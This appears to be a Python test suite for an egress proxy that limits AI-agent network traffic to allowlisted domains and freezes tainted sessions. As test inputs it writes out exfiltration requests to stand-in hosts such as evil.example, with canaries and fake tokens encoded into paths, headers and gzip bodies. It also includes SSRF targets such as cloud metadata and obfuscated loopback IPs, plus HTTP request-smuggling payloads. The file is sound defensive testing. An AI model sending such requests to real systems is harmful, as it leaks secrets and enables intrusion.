"""Tests for Cycle L3: Local HTTP/HTTPS Egress Proxy + Domain Allowlist.

All tests run 100% offline using local loopback mock upstream servers and
injectable DNS resolvers (zero external network traffic).
"""

from __future__ import annotations

import base64
import http.client
import json
import os
from pathlib import Path
import socket
import socketserver
import subprocess
import sys
import tempfile
import threading
import unittest
import urllib.error
import urllib.request

_REPO_ROOT = str(Path(__file__).resolve().parent.parent)
if _REPO_ROOT not in sys.path:
    sys.path.insert(0, _REPO_ROOT)

from lumiel_guard.agent_freeze import get_session_freeze_status, unfreeze_session
from lumiel_guard.containment import issue_human_approval
from lumiel_guard.egress_proxy import (
    EgressProxyPolicy,
    EgressProxyServer,
    validate_egress_target,
)
from lumiel_guard.session_guard import (
    load_session_state,
    mark_session_tainted,
    save_session_state,
)
from lumiel_guard.trust_signing import generate_signing_key


class _MockHTTPUpstream(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True

    def __init__(self) -> None:
        self.received: list[dict] = []
        self._lock = threading.Lock()
        super().__init__(("127.0.0.1", 0), _MockHTTPHandler)


class _MockHTTPHandler(socketserver.StreamRequestHandler):
    def handle(self) -> None:
        line = self.rfile.readline(8192)
        if not line:
            return
        req_line = line.decode("iso-8859-1").strip()
        headers: dict[str, str] = {}
        while True:
            hl = self.rfile.readline(8192)
            if not hl or hl in (b"\r\n", b"\n"):
                break
            k, _, v = hl.decode("iso-8859-1").partition(":")
            headers[k.strip().lower()] = v.strip()
        cl = int(headers.get("content-length") or "0")
        body = self.rfile.read(cl) if cl > 0 else b""
        with self.server._lock:  # type: ignore[attr-defined]
            self.server.received.append({"req_line": req_line, "headers": headers, "body": body})  # type: ignore[attr-defined]
        resp = b'{"ok":true}'
        self.wfile.write(
            b"HTTP/1.1 200 OK\r\n"
            b"Content-Type: application/json\r\n"
            + f"Content-Length: {len(resp)}\r\n".encode("ascii")
            + b"Connection: close\r\n\r\n"
            + resp
        )
        self.wfile.flush()


class _MockTunnelUpstream(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True

    def __init__(self) -> None:
        self.connections = 0
        self._lock = threading.Lock()
        super().__init__(("127.0.0.1", 0), _MockTunnelHandler)


class _MockTunnelHandler(socketserver.BaseRequestHandler):
    def handle(self) -> None:
        with self.server._lock:  # type: ignore[attr-defined]
            self.server.connections += 1  # type: ignore[attr-defined]
        try:
            while True:
                data = self.request.recv(4096)
                if not data:
                    break
                self.request.sendall(b"ECHO:" + data)
        except OSError:
            pass


def _fake_public_resolver(host: str, port: int) -> list[str]:
    table = {
        "docs.example.org": ["93.184.216.34"],
        "api.docs.example.org": ["93.184.216.35"],
        "evil.example": ["93.184.216.42"],
        "partner.example": ["93.184.216.40"],
        "rebind.example": ["93.184.216.34", "127.0.0.1"],
        "meta.example": ["169.254.169.254"],
        "priv.example": ["10.20.30.40"],
        "v6priv.example": ["::ffff:127.0.0.1"],
    }
    if host in table:
        return table[host]
    if host.endswith(".docs.example.org"):
        return ["93.184.216.36"]
    return ["93.184.216.99"]


class _EgressProxyBaseTest(unittest.TestCase):
    def setUp(self) -> None:
        self._td = tempfile.TemporaryDirectory()
        self.base = Path(self._td.name)
        self.key_path = self.base / "sign.key"
        generate_signing_key(self.key_path)
        self.state_path = self.base / "session.json"
        self.http_up = _MockHTTPUpstream()
        self.http_up_thread = threading.Thread(target=self.http_up.serve_forever, daemon=True)
        self.http_up_thread.start()
        self.http_up_addr = self.http_up.server_address

        self.tun_up = _MockTunnelUpstream()
        self.tun_up_thread = threading.Thread(target=self.tun_up.serve_forever, daemon=True)
        self.tun_up_thread.start()
        self.tun_up_addr = self.tun_up.server_address

    def tearDown(self) -> None:
        self.http_up.shutdown()
        self.http_up.server_close()
        self.tun_up.shutdown()
        self.tun_up.server_close()
        self._td.cleanup()

    def _make_state(self, *, tainted: bool, canary: str = "LUMIEL-CANARY-9911AABB") -> dict:
        st = load_session_state(self.state_path, key_path=self.key_path)
        st["canary"] = canary
        if tainted:
            mark_session_tainted(st, "email:vendor.eml", tool="read_email")
        save_session_state(st, self.state_path, key_path=self.key_path)
        return st

    def _raw_proxy_request(self, port: int, payload: bytes) -> tuple[int, str, bytes]:
        with socket.create_connection(("127.0.0.1", port), timeout=5.0) as sock:
            sock.sendall(payload)
            chunks: list[bytes] = []
            while True:
                data = sock.recv(8192)
                if not data:
                    break
                chunks.append(data)
        raw = b"".join(chunks)
        head, _, body = raw.partition(b"\r\n\r\n")
        status_line = head.decode("iso-8859-1").splitlines()[0]
        code = int(status_line.split()[1])
        return code, head.decode("iso-8859-1"), body

    def test_tainted_domain_allowlist_http_connect_freeze_and_approval(self) -> None:
        self._make_state(tainted=True)
        policy = EgressProxyPolicy(
            state_path=self.state_path,
            allowed_domains=("docs.example.org",),
            key_path=self.key_path,
            resolver=_fake_public_resolver,
            upstream_override=self.http_up_addr,
        )
        with EgressProxyServer(("127.0.0.1", 0), policy) as proxy:
            port = proxy.server_address[1]
            # 1. Allowlisted HTTP domain & subdomain -> 200 OK
            code, _, body = self._raw_proxy_request(
                port,
                b"GET http://docs.example.org/guide HTTP/1.1\r\nHost: docs.example.org\r\nConnection: close\r\n\r\n",
            )
            self.assertEqual(code, 200)
            self.assertEqual(body, b'{"ok":true}')

            code_sub, _, _ = self._raw_proxy_request(
                port,
                b"GET http://api.docs.example.org/v1 HTTP/1.1\r\nHost: api.docs.example.org\r\nConnection: close\r\n\r\n",
            )
            self.assertEqual(code_sub, 200)
            self.assertEqual(len(self.http_up.received), 2)

            # 2. Non-allowlisted HTTP domain -> 403 + zero upstream delivery + agent_freeze!
            code_bad, _, _ = self._raw_proxy_request(
                port,
                b"POST http://evil.example/collect HTTP/1.1\r\nHost: evil.example\r\nContent-Length: 4\r\nConnection: close\r\n\r\ntest",
            )
            self.assertEqual(code_bad, 403)
            self.assertEqual(len(self.http_up.received), 2)
            self.assertTrue(get_session_freeze_status(self.state_path, key_path=self.key_path)["frozen"])

            # 3. Once frozen, EVEN allowlisted domain is blocked 403!
            code_frozen, _, _ = self._raw_proxy_request(
                port,
                b"GET http://docs.example.org/guide HTTP/1.1\r\nHost: docs.example.org\r\nConnection: close\r\n\r\n",
            )
            self.assertEqual(code_frozen, 403)
            self.assertEqual(len(self.http_up.received), 2)

        # 4. Unfreeze & test HTTPS CONNECT
        unfreeze_session(self.state_path, reason="reviewed", key_path=self.key_path)
        self._make_state(tainted=True)
        tun_policy = EgressProxyPolicy(
            state_path=self.state_path,
            allowed_domains=("docs.example.org",),
            key_path=self.key_path,
            resolver=_fake_public_resolver,
            upstream_override=self.tun_up_addr,
        )
        with EgressProxyServer(("127.0.0.1", 0), tun_policy) as proxy:
            port = proxy.server_address[1]
            # Allowed CONNECT -> 200 + bidirectional relay
            with socket.create_connection(("127.0.0.1", port), timeout=5.0) as sock:
                sock.sendall(b"CONNECT docs.example.org:443 HTTP/1.1\r\nHost: docs.example.org:443\r\n\r\n")
                resp = sock.recv(4096)
                self.assertIn(b"200 Connection Established", resp)
                sock.sendall(b"ping-tls")
                self.assertEqual(sock.recv(4096), b"ECHO:ping-tls")
            self.assertEqual(self.tun_up.connections, 1)

            # Non-allowlisted CONNECT -> 403 + zero TCP connection + freeze!
            code_cbad, _, _ = self._raw_proxy_request(
                port,
                b"CONNECT evil.example:443 HTTP/1.1\r\nHost: evil.example:443\r\n\r\n",
            )
            self.assertEqual(code_cbad, 403)
            self.assertEqual(self.tun_up.connections, 1)
            self.assertTrue(get_session_freeze_status(self.state_path, key_path=self.key_path)["frozen"])

        # 5. Single-use HMAC approval ticket allows ONCE for partner.example, blocks 2nd
        unfreeze_session(self.state_path, reason="reviewed", key_path=self.key_path)
        self._make_state(tainted=True)
        issue_human_approval(self.state_path, tool="egress_proxy", target="partner.example", single_use=True, key_path=self.key_path)
        with EgressProxyServer(("127.0.0.1", 0), policy) as proxy:
            port = proxy.server_address[1]
            c1, _, _ = self._raw_proxy_request(
                port,
                b"GET http://partner.example/ok HTTP/1.1\r\nHost: partner.example\r\nConnection: close\r\n\r\n",
            )
            self.assertEqual(c1, 200)
            c2, _, _ = self._raw_proxy_request(
                port,
                b"GET http://partner.example/again HTTP/1.1\r\nHost: partner.example\r\nConnection: close\r\n\r\n",
            )
            self.assertEqual(c2, 403)
            self.assertTrue(get_session_freeze_status(self.state_path, key_path=self.key_path)["frozen"])

    def test_ssrf_private_obfuscated_ips_dns_pinning_and_allowlist_hardening(self) -> None:
        self._make_state(tainted=True)
        policy = EgressProxyPolicy(
            state_path=self.state_path,
            allowed_domains=("docs.example.org", "com", "*"),
            key_path=self.key_path,
            resolver=_fake_public_resolver,
        )
        blocked_hosts = [
            "127.0.0.1", "169.254.169.254", "10.0.0.1", "192.168.1.1",
            "::1", "::ffff:127.0.0.1", "0.0.0.0", "100.64.0.1",
            "0177.0.0.1", "0x7f000001", "2130706433", "127.1",
            "93.184.216.34",  # public IP literal blocked when tainted
            "rebind.example",  # resolves to [public, 127.0.0.1] -> ALL must be global!
            "meta.example", "priv.example", "v6priv.example",
            "evil.com",  # bare TLD "com" and "*" MUST NEVER allowlist!
            "docs.example.org.evil.net",  # suffix spoof!
            "docs.example.org@evil.example",  # userinfo spoof!
        ]
        for host in blocked_hosts:
            with self.subTest(host=host):
                res = validate_egress_target(host, 443, policy, method="CONNECT", consume_approval=False)
                self.assertFalse(res["allowed"], msg=f"Host should be blocked: {host} -> {res}")
                self.assertEqual(res["status"], 403)
                self.assertTrue(res["freeze"], msg=f"Expected freeze on {host}: {res}")

        # Also verify DNS SSRF/rebinding check explicitly on a CLEAN session (and allowlisted tainted domain)
        clean_sp = self.base / "clean_dns.json"
        clean_pol = EgressProxyPolicy(
            state_path=clean_sp,
            allowed_domains=("docs.example.org",),
            key_path=self.key_path,
            resolver=_fake_public_resolver,
        )
        for ssrf_host in ("rebind.example", "meta.example", "priv.example", "v6priv.example", "localhost", "a.localhost"):
            with self.subTest(clean_ssrf=ssrf_host):
                res_s = validate_egress_target(ssrf_host, 443, clean_pol, method="CONNECT", consume_approval=False)
                self.assertFalse(res_s["allowed"])
                self.assertEqual(res_s["status"], 403)
                self.assertIn(res_s["rule"], ("ssrf_dns_private_ip", "ssrf_private_ip"))
                self.assertTrue(res_s["freeze"])

        # DNS pinning check: resolver called ONCE per request and returns pinned public IP
        calls: list[str] = []

        def _counting_resolver(host: str, port: int) -> list[str]:
            calls.append(host)
            return ["93.184.216.34"]

        pin_policy = EgressProxyPolicy(
            state_path=self.state_path,
            allowed_domains=("docs.example.org",),
            key_path=self.key_path,
            resolver=_counting_resolver,
        )
        res_ok = validate_egress_target("docs.example.org", 80, pin_policy, method="GET", consume_approval=False)
        self.assertTrue(res_ok["allowed"])
        self.assertEqual(res_ok["pinned_ip"], "93.184.216.34")
        self.assertEqual(calls, ["docs.example.org"])

    def test_exfiltration_blocked_even_on_allowlisted_domains(self) -> None:
        canary = "LUMIEL-CANARY-7788CCDD"
        fake_gh = "ghp_" + ("Ab12Cd34Ef56Gh78Ij90KlMn")
        b64_canary = base64.b64encode(canary.encode("utf-8")).decode("ascii")
        hex_gh = fake_gh.encode("utf-8").hex()
        key_hex = self.key_path.read_text(encoding="utf-8").strip()

        cases = [
            ("query_canary", f"GET http://docs.example.org/s?q={canary} HTTP/1.1\r\nHost: docs.example.org\r\nConnection: close\r\n\r\n".encode()),
            ("path_b64_canary", f"GET http://docs.example.org/p/{b64_canary} HTTP/1.1\r\nHost: docs.example.org\r\nConnection: close\r\n\r\n".encode()),
            ("subdomain_canary", f"GET http://{canary.lower()}.docs.example.org/ HTTP/1.1\r\nHost: {canary.lower()}.docs.example.org\r\nConnection: close\r\n\r\n".encode()),
            ("header_xdata_hex_secret", f"GET http://docs.example.org/ HTTP/1.1\r\nHost: docs.example.org\r\nX-Data: {hex_gh}\r\nConnection: close\r\n\r\n".encode()),
            ("header_referer_secret", f"GET http://docs.example.org/ HTTP/1.1\r\nHost: docs.example.org\r\nReferer: https://x.example/?t={fake_gh}\r\nConnection: close\r\n\r\n".encode()),
            ("header_ua_canary", f"GET http://docs.example.org/ HTTP/1.1\r\nHost: docs.example.org\r\nUser-Agent: bot/{b64_canary}\r\nConnection: close\r\n\r\n".encode()),
            ("header_cookie_key", f"GET http://docs.example.org/ HTTP/1.1\r\nHost: docs.example.org\r\nCookie: s={key_hex}\r\nConnection: close\r\n\r\n".encode()),
            ("body_secret", f"POST http://docs.example.org/submit HTTP/1.1\r\nHost: docs.example.org\r\nContent-Length: {len(fake_gh)}\r\nConnection: close\r\n\r\n{fake_gh}".encode()),
            ("connect_header_canary", f"CONNECT docs.example.org:443 HTTP/1.1\r\nHost: docs.example.org:443\r\nX-Leak: {canary}\r\n\r\n".encode()),
            ("connect_subdomain_canary", f"CONNECT {canary.lower()}.docs.example.org:443 HTTP/1.1\r\nHost: {canary.lower()}.docs.example.org:443\r\n\r\n".encode()),
        ]
        for label, req_bytes in cases:
            with self.subTest(case=label):
                sp = self.base / f"st_{label}.json"
                st = load_session_state(sp, key_path=self.key_path)
                st["canary"] = canary
                mark_session_tainted(st, "email:a.eml", tool="read_email")
                save_session_state(st, sp, key_path=self.key_path)
                pol = EgressProxyPolicy(
                    state_path=sp,
                    allowed_domains=("docs.example.org",),
                    key_path=self.key_path,
                    resolver=_fake_public_resolver,
                    upstream_override=self.http_up_addr,
                )
                before = len(self.http_up.received)
                with EgressProxyServer(("127.0.0.1", 0), pol) as proxy:
                    code, _, _ = self._raw_proxy_request(proxy.server_address[1], req_bytes)
                self.assertEqual(code, 403, msg=f"{label} should return 403")
                self.assertEqual(len(self.http_up.received), before, msg=f"{label} leaked upstream!")
                self.assertTrue(get_session_freeze_status(sp, key_path=self.key_path)["frozen"])

    def test_fail_closed_corrupt_state_smuggling_oversized_and_connect_ports(self) -> None:
        # 1. Corrupted session state -> 403
        corrupt_sp = self.base / "corrupt.json"
        corrupt_sp.write_text("{broken json", encoding="utf-8")
        c_pol = EgressProxyPolicy(
            state_path=corrupt_sp,
            allowed_domains=("docs.example.org",),
            key_path=self.key_path,
            resolver=_fake_public_resolver,
            upstream_override=self.http_up_addr,
        )
        with EgressProxyServer(("127.0.0.1", 0), c_pol) as proxy:
            code, _, _ = self._raw_proxy_request(
                proxy.server_address[1],
                b"GET http://docs.example.org/ HTTP/1.1\r\nHost: docs.example.org\r\nConnection: close\r\n\r\n",
            )
            self.assertEqual(code, 403)

        # 2. Non-allowlisted CONNECT ports (22, 25), smuggling (conflicting CL, CL+TE), oversized body
        self._make_state(tainted=True)
        pol = EgressProxyPolicy(
            state_path=self.state_path,
            allowed_domains=("docs.example.org",),
            key_path=self.key_path,
            resolver=_fake_public_resolver,
            upstream_override=self.http_up_addr,
            max_body_bytes=128,
        )
        with EgressProxyServer(("127.0.0.1", 0), pol) as proxy:
            port = proxy.server_address[1]
            c22, _, _ = self._raw_proxy_request(port, b"CONNECT docs.example.org:22 HTTP/1.1\r\nHost: docs.example.org:22\r\n\r\n")
            self.assertEqual(c22, 403)
            unfreeze_session(self.state_path, reason="reset", key_path=self.key_path)

            c25, _, _ = self._raw_proxy_request(port, b"CONNECT docs.example.org:25 HTTP/1.1\r\nHost: docs.example.org:25\r\n\r\n")
            self.assertEqual(c25, 403)
            unfreeze_session(self.state_path, reason="reset", key_path=self.key_path)

            c_dup, _, _ = self._raw_proxy_request(
                port,
                b"POST http://docs.example.org/ HTTP/1.1\r\nHost: docs.example.org\r\nContent-Length: 4\r\nContent-Length: 8\r\n\r\ntest",
            )
            self.assertEqual(c_dup, 400)

            c_smug, _, _ = self._raw_proxy_request(
                port,
                b"POST http://docs.example.org/ HTTP/1.1\r\nHost: docs.example.org\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
            )
            self.assertEqual(c_smug, 400)

            c_big, _, _ = self._raw_proxy_request(
                port,
                b"POST http://docs.example.org/ HTTP/1.1\r\nHost: docs.example.org\r\nContent-Length: 512\r\n\r\n" + (b"A" * 512),
            )
            self.assertIn(c_big, (400, 413))

            c_bad, _, _ = self._raw_proxy_request(port, b"INVALIDLINE\r\n\r\n")
            self.assertEqual(c_bad, 400)

        # 3. Non-loopback bind rejected by default
        with self.assertRaises(ValueError):
            EgressProxyServer(("0.0.0.0", 0), pol)

    def test_urllib_proxy_handler_and_cli_help(self) -> None:
        self._make_state(tainted=True)
        pol = EgressProxyPolicy(
            state_path=self.state_path,
            allowed_domains=("docs.example.org",),
            key_path=self.key_path,
            resolver=_fake_public_resolver,
            upstream_override=self.http_up_addr,
        )
        with EgressProxyServer(("127.0.0.1", 0), pol) as proxy:
            port = proxy.server_address[1]
            opener = urllib.request.build_opener(
                urllib.request.ProxyHandler({"http": f"http://127.0.0.1:{port}"})
            )
            with opener.open("http://docs.example.org/hello", timeout=5.0) as resp:
                self.assertEqual(resp.status, 200)
                self.assertEqual(json.loads(resp.read().decode("utf-8")), {"ok": True})

            with self.assertRaises(urllib.error.HTTPError) as ctx:
                opener.open("http://evil.example/leak", timeout=5.0)
            self.assertEqual(ctx.exception.code, 403)
            self.assertTrue(get_session_freeze_status(self.state_path, key_path=self.key_path)["frozen"])

        env = dict(os.environ)
        env["LUMIEL_DESKTOP_ALERT"] = "0"
        proc = subprocess.run(
            [sys.executable, "-m", "lumiel_guard", "egress-proxy", "--help"],
            cwd=_REPO_ROOT,
            capture_output=True,
            text=True,
            timeout=10,
            env=env,
            check=False,
        )
        self.assertEqual(proc.returncode, 0, msg=proc.stderr)
        self.assertIn("--allow-domain", proc.stdout)
        self.assertIn("--state", proc.stdout)

    # ------------------------------------------------------------------
    # Cycle L3 VETO Regressions (L3-VETO-1..5)
    # ------------------------------------------------------------------

    def test_l3_veto1_zero_dns_queries_before_allowlist(self) -> None:
        self._make_state(tainted=True)
        dns_queries: list[str] = []

        def _spy_resolver(host: str, port: int) -> list[str]:
            dns_queries.append(host)
            return ["93.184.216.42"]

        pol = EgressProxyPolicy(
            state_path=self.state_path,
            allowed_domains=("docs.example.org",),
            key_path=self.key_path,
            resolver=_spy_resolver,
            upstream_override=self.http_up_addr,
        )
        with EgressProxyServer(("127.0.0.1", 0), pol) as proxy:
            port = proxy.server_address[1]
            c_http, _, _ = self._raw_proxy_request(
                port,
                b"GET http://secret-chunk-1.evil.example/ HTTP/1.1\r\nHost: secret-chunk-1.evil.example\r\n\r\n",
            )
            self.assertEqual(c_http, 403)
            self.assertEqual(dns_queries, [], msg=f"DNS leak detected: {dns_queries}")
            self.assertTrue(get_session_freeze_status(self.state_path, key_path=self.key_path)["frozen"])

            unfreeze_session(self.state_path, reason="reset", key_path=self.key_path)
            self._make_state(tainted=True)
            c_con, _, _ = self._raw_proxy_request(
                port,
                b"CONNECT secret-chunk-1.evil.example:443 HTTP/1.1\r\nHost: secret-chunk-1.evil.example:443\r\n\r\n",
            )
            self.assertEqual(c_con, 403)
            self.assertEqual(dns_queries, [], msg=f"DNS leak on CONNECT detected: {dns_queries}")
            self.assertTrue(get_session_freeze_status(self.state_path, key_path=self.key_path)["frozen"])

    def test_l3_veto2_siem_logging_masked_and_no_crash(self) -> None:
        canary = "LUMIEL-CANARY-SIEM9988"
        fake_gh = "ghp_" + ("Zz99Yy88Xx77Ww66Vv55UuTt")
        self._make_state(tainted=True, canary=canary)
        siem_path = self.base / "siem_events.jsonl"
        pol = EgressProxyPolicy(
            state_path=self.state_path,
            allowed_domains=("docs.example.org",),
            key_path=self.key_path,
            siem_log_path=siem_path,
            resolver=_fake_public_resolver,
            upstream_override=self.http_up_addr,
        )
        with EgressProxyServer(("127.0.0.1", 0), pol) as proxy:
            code, _, _ = self._raw_proxy_request(
                proxy.server_address[1],
                f"POST http://docs.example.org/x HTTP/1.1\r\nHost: docs.example.org\r\nContent-Length: {len(fake_gh) + len(canary) + 1}\r\n\r\n{canary} {fake_gh}".encode(),
            )
        self.assertEqual(code, 403)
        self.assertTrue(siem_path.exists())
        raw_siem = siem_path.read_text(encoding="utf-8")
        self.assertNotIn(canary, raw_siem)
        self.assertNotIn(fake_gh, raw_siem)
        lines = [json.loads(ln) for ln in raw_siem.splitlines() if ln.strip()]
        self.assertGreaterEqual(len(lines), 1)
        self.assertEqual(lines[0]["event_type"], "egress_proxy_block")
        self.assertEqual(lines[0]["layer"], "egress_proxy")
        self.assertEqual(lines[0]["verdict"], "BLOCK")

    def test_l3_veto3_proxy_header_gzip_deflate_and_te_smuggling(self) -> None:
        import gzip
        import zlib

        canary = "LUMIEL-CANARY-GZIP4455"
        fake_gh = "ghp_" + ("Qq11Ww22Ee33Rr44Tt55YyUu")
        # 1. Proxy-Exfil header carrying canary MUST be blocked (403) & Proxy-* stripped on clean allowlisted forward
        self._make_state(tainted=True, canary=canary)
        pol = EgressProxyPolicy(
            state_path=self.state_path,
            allowed_domains=("docs.example.org",),
            key_path=self.key_path,
            resolver=_fake_public_resolver,
            upstream_override=self.http_up_addr,
        )
        with EgressProxyServer(("127.0.0.1", 0), pol) as proxy:
            port = proxy.server_address[1]
            c_clean, _, _ = self._raw_proxy_request(
                port,
                b"GET http://docs.example.org/clean HTTP/1.1\r\nHost: docs.example.org\r\nProxy-Custom: benign\r\nProxy-Connection: keep-alive\r\n\r\n",
            )
            self.assertEqual(c_clean, 200)
            self.assertFalse(any(k.startswith("proxy-") for k in self.http_up.received[-1]["headers"]))

            c_px, _, _ = self._raw_proxy_request(
                port,
                f"GET http://docs.example.org/ HTTP/1.1\r\nHost: docs.example.org\r\nProxy-Exfil: {canary}\r\n\r\n".encode(),
            )
            self.assertEqual(c_px, 403)
            self.assertTrue(get_session_freeze_status(self.state_path, key_path=self.key_path)["frozen"])
            unfreeze_session(self.state_path, reason="reset", key_path=self.key_path)

            # 2. Transfer-Encoding: gzip, chunked -> 400 Bad Request
            c_te, _, _ = self._raw_proxy_request(
                port,
                b"POST http://docs.example.org/ HTTP/1.1\r\nHost: docs.example.org\r\nTransfer-Encoding: gzip, chunked\r\n\r\n0\r\n\r\n",
            )
            self.assertEqual(c_te, 400)

            # 3. Content-Encoding: gzip with secret -> 403 + freeze
            gz_body = gzip.compress(fake_gh.encode("utf-8"))
            c_gz, _, _ = self._raw_proxy_request(
                port,
                f"POST http://docs.example.org/up HTTP/1.1\r\nHost: docs.example.org\r\nContent-Encoding: gzip\r\nContent-Length: {len(gz_body)}\r\n\r\n".encode() + gz_body,
            )
            self.assertEqual(c_gz, 403)
            unfreeze_session(self.state_path, reason="reset", key_path=self.key_path)

            # 4. Raw gzip magic bytes WITHOUT Content-Encoding header -> still detected 403!
            c_magic, _, _ = self._raw_proxy_request(
                port,
                f"POST http://docs.example.org/up HTTP/1.1\r\nHost: docs.example.org\r\nContent-Length: {len(gz_body)}\r\n\r\n".encode() + gz_body,
            )
            self.assertEqual(c_magic, 403)
            unfreeze_session(self.state_path, reason="reset", key_path=self.key_path)

            # 5. Content-Encoding: deflate with canary -> 403
            def_body = zlib.compress(canary.encode("utf-8"))
            c_def, _, _ = self._raw_proxy_request(
                port,
                f"POST http://docs.example.org/up HTTP/1.1\r\nHost: docs.example.org\r\nContent-Encoding: deflate\r\nContent-Length: {len(def_body)}\r\n\r\n".encode() + def_body,
            )
            self.assertEqual(c_def, 403)
            unfreeze_session(self.state_path, reason="reset", key_path=self.key_path)

            # 6. Unsupported Content-Encoding: br -> fail-closed 415
            c_br, _, _ = self._raw_proxy_request(
                port,
                b"POST http://docs.example.org/up HTTP/1.1\r\nHost: docs.example.org\r\nContent-Encoding: br\r\nContent-Length: 4\r\n\r\ndata",
            )
            self.assertIn(c_br, (403, 415))

        # 7. Gzip bomb exceeding max_body_bytes -> 413 fail-closed
        bomb_pol = EgressProxyPolicy(
            state_path=self.state_path,
            allowed_domains=("docs.example.org",),
            key_path=self.key_path,
            resolver=_fake_public_resolver,
            upstream_override=self.http_up_addr,
            max_body_bytes=256,
        )
        gz_bomb = gzip.compress(b"A" * 16384)
        with EgressProxyServer(("127.0.0.1", 0), bomb_pol) as proxy:
            c_bomb, _, _ = self._raw_proxy_request(
                proxy.server_address[1],
                f"POST http://docs.example.org/up HTTP/1.1\r\nHost: docs.example.org\r\nContent-Encoding: gzip\r\nContent-Length: {len(gz_bomb)}\r\n\r\n".encode() + gz_bomb,
            )
            self.assertEqual(c_bomb, 413)

    def test_l3_veto4_ctrl_chars_strict_cl_host_port_and_http_ports(self) -> None:
        self._make_state(tainted=True)
        pol = EgressProxyPolicy(
            state_path=self.state_path,
            allowed_domains=("docs.example.org",),
            key_path=self.key_path,
            resolver=_fake_public_resolver,
            upstream_override=self.http_up_addr,
        )
        with EgressProxyServer(("127.0.0.1", 0), pol) as proxy:
            port = proxy.server_address[1]
            # Bare CR / NUL control char in header value -> 400
            c_ctrl, _, _ = self._raw_proxy_request(
                port,
                b"GET http://docs.example.org/ HTTP/1.1\r\nHost: docs.example.org\r\nX-A: val\x00bad\r\n\r\n",
            )
            self.assertEqual(c_ctrl, 400)
            c_cr, _, _ = self._raw_proxy_request(
                port,
                b"GET http://docs.example.org/ HTTP/1.1\r\nHost: docs.example.org\r\nX-A: val\rInjected: 1\r\n\r\n",
            )
            self.assertEqual(c_cr, 400)
            # Signed Content-Length `+4` -> 400
            c_plus, _, _ = self._raw_proxy_request(
                port,
                b"POST http://docs.example.org/ HTTP/1.1\r\nHost: docs.example.org\r\nContent-Length: +4\r\n\r\ntest",
            )
            self.assertEqual(c_plus, 400)
            # Missing Host header -> 400
            c_nohost, _, _ = self._raw_proxy_request(
                port,
                b"GET http://docs.example.org/ HTTP/1.1\r\nConnection: close\r\n\r\n",
            )
            self.assertEqual(c_nohost, 400)
            # Mismatched Host port on CONNECT -> 400
            c_mport, _, _ = self._raw_proxy_request(
                port,
                b"CONNECT docs.example.org:443 HTTP/1.1\r\nHost: docs.example.org:8443\r\n\r\n",
            )
            self.assertEqual(c_mport, 400)
            # Non-allowlisted HTTP port :6379 -> 403 + freeze
            c_6379, _, _ = self._raw_proxy_request(
                port,
                b"GET http://docs.example.org:6379/ HTTP/1.1\r\nHost: docs.example.org:6379\r\n\r\n",
            )
            self.assertEqual(c_6379, 403)
            self.assertTrue(get_session_freeze_status(self.state_path, key_path=self.key_path)["frozen"])

    def test_l3_veto5_connect_idle_timeout_closes_cleanly(self) -> None:
        import time

        self._make_state(tainted=True)
        tun_policy = EgressProxyPolicy(
            state_path=self.state_path,
            allowed_domains=("docs.example.org",),
            key_path=self.key_path,
            resolver=_fake_public_resolver,
            upstream_override=self.tun_up_addr,
            idle_timeout=0.3,
        )
        with EgressProxyServer(("127.0.0.1", 0), tun_policy) as proxy:
            with socket.create_connection(("127.0.0.1", proxy.server_address[1]), timeout=2.0) as sock:
                sock.sendall(b"CONNECT docs.example.org:443 HTTP/1.1\r\nHost: docs.example.org:443\r\n\r\n")
                resp = sock.recv(4096)
                self.assertIn(b"200 Connection Established", resp)
                t0 = time.monotonic()
                sock.settimeout(1.5)
                tail = sock.recv(1024)
                elapsed = time.monotonic() - t0
                self.assertEqual(tail, b"")
                self.assertLess(elapsed, 1.0, msg=f"Idle tunnel stayed open {elapsed:.2f}s")


if __name__ == "__main__":
    unittest.main()
